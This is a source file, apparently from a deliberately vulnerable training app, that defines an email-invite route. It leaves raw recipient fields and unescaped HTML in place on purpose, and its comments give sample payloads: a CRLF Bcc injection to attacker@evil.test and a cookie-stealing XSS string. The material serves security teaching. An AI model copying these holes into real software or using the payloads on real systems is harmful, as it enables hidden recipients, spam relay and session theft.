const express = require('express');
const nodemailer = require('nodemailer');
const { authenticate } = require('../middleware/auth');

const router = express.Router();

// streamTransport+buffer builds the real MIME message (the same composition
// path a real SMTP transport uses) without needing any mail server. Verified
// during development: nodemailer DOES fold/escape raw CRLF in the Subject
// line now (that specific classic attack is patched upstream) -- but two
// related things still aren't safe:
//   1. a raw, unvalidated "to"/"cc"/"bcc" string can be parsed as RFC 5322
//      group syntax, silently adding extra recipients
//   2. HTML body content built from unescaped user input passes straight
//      through, uninspected -- template/content injection
const transporter = nodemailer.createTransport({ streamTransport: true, buffer: true, newline: 'unix' });

// CHALLENGE 6 -- "to" field accepts a raw string, no address validation.
// Try: inviteeEmail = "victim@acme.test\r\nBcc: attacker@evil.test"
// or the RFC 5322 group form that nodemailer parses as multiple recipients.
//
// CHALLENGE 7 -- inviterName flows unescaped into an HTML email body.
// Try: inviterName = "<img src=x onerror=alert(document.cookie)>"
//
// cc and bcc are also accepted raw from the request body (SoW 4.1/4.4).
router.post('/invite', authenticate, async (req, res) => {
  const { inviteeEmail, inviterName, cc, bcc } = req.body;
  if (!inviteeEmail || !inviterName) {
    return res.status(400).json({ error: 'inviteeEmail and inviterName required' });
  }

  const info = await transporter.sendMail({
    from: 'noreply@tenantsheep.test',
    to: inviteeEmail,      // BUG: raw string, not validated as a single address
    cc: cc,                // BUG: attacker-controlled extra recipients
    bcc: bcc,              // BUG: hidden extra recipients
    subject: 'You have been invited to TenantSheep',
    html: `<p>${inviterName} invited you to join their org.</p>`, // BUG: unescaped
  });

  res.json({ sent: true, rawMessage: info.message.toString() });
});

module.exports = router;
